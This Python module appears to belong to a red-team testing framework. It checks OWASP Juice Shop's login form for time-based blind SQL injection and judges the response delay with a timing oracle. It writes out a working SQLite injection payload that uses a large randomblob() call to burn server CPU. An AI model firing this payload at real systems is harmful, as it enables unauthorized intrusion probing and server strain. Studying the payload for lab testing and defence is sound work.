"""Time-based blind SQL injection in Juice Shop's own login form (not DVWA).

New, standalone file (see `sqli_error_based_juice_shop.py`'s docstring for context). Juice
Shop's SQLite backend has no `SLEEP()` (the reason `sqli_time_blind.py`, DVWA's sibling module,
gives for why no default timing sampler exists for Juice Shop in this codebase) -- but SQLite
can still be made to burn real CPU time inside the query itself, via a `randomblob()` call
large enough to measure. Confirmed live before writing this module (`/rest/user/login`,
`email` field):

    "' OR (SELECT length(randomblob(300000000)))<0 --"  -> HTTP 401 (same as baseline: the
        condition is false either way), median ~550-700ms, vs a plain baseline's ~20ms

The payload's own condition (`<0`) is always false, so the login result (401, generic message)
is identical to an ordinary wrong-password attempt either way -- there is no content signal to
diff here at all, which is exactly what makes this a genuinely *blind* injection: the only
observable difference is time. `TimingOracle` alone carries the verdict in this module (unlike
`sqli_time_blind.py`'s DVWA version, where timing only ever corroborates an existing boolean
diff) because there is no boolean diff available to corroborate -- both arms return the same
401 by construction, so timing is the only channel that exists, not a weaker substitute for one.
"""

from red.adapters.http import HttpResult, HttpTool
from red.lab import JUICE_SHOP
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.timing import TimingOracle

LOGIN_PATH = "/rest/user/login"
BASELINE_EMAIL = "nonexistent-timing-baseline@test.local"
DELAY_EMAIL = "' OR (SELECT length(randomblob({blob_size})))<0 --"
BLOB_SIZE = 300_000_000
# Calibrated against this lab: randomblob(3e8) costs ~550-700ms server-side vs a ~20ms baseline.
# Conservative relative to that gap so ordinary jitter cannot pass.
EXPECTED_DELAY_MS = 300
SAMPLES = 3


def _login(http: HttpTool, base_url: str, email: str) -> HttpResult:
    return http.request("POST", base_url.rstrip("/") + LOGIN_PATH, json={"email": email, "password": "x"})


def judge(baseline_ms: list[float], injected_ms: list[float]) -> tuple:
    """Pure decision: a test can drive it with fixed sample lists, no real network delay."""
    return TimingOracle(
        baseline_ms, injected_ms, delay_ms=EXPECTED_DELAY_MS,
        requests=[
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={BASELINE_EMAIL!r}"},
            {"method": "POST", "path": LOGIN_PATH, "note": f"email={DELAY_EMAIL.format(blob_size=BLOB_SIZE)!r}"},
        ],
    ).judge()


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Time-based blind SQL injection in Juice Shop's login email field (randomblob delay)",
        cwe_id="CWE-89",
        stride_category="Tampering",
        mitre_technique_id="T1190",
        target=url,
        severity="critical",
    )


def run(http: HttpTool, *, base_url: str = JUICE_SHOP, samples: int = SAMPLES) -> VerifiedFinding | None:
    url = base_url.rstrip("/") + LOGIN_PATH
    baseline_ms = [_login(http, base_url, BASELINE_EMAIL).elapsed_ms for _ in range(samples)]
    injected_ms = [
        _login(http, base_url, DELAY_EMAIL.format(blob_size=BLOB_SIZE)).elapsed_ms for _ in range(samples)
    ]
    verdict, proof = judge(baseline_ms, injected_ms)
    return keep(_candidate(url), verdict, proof)
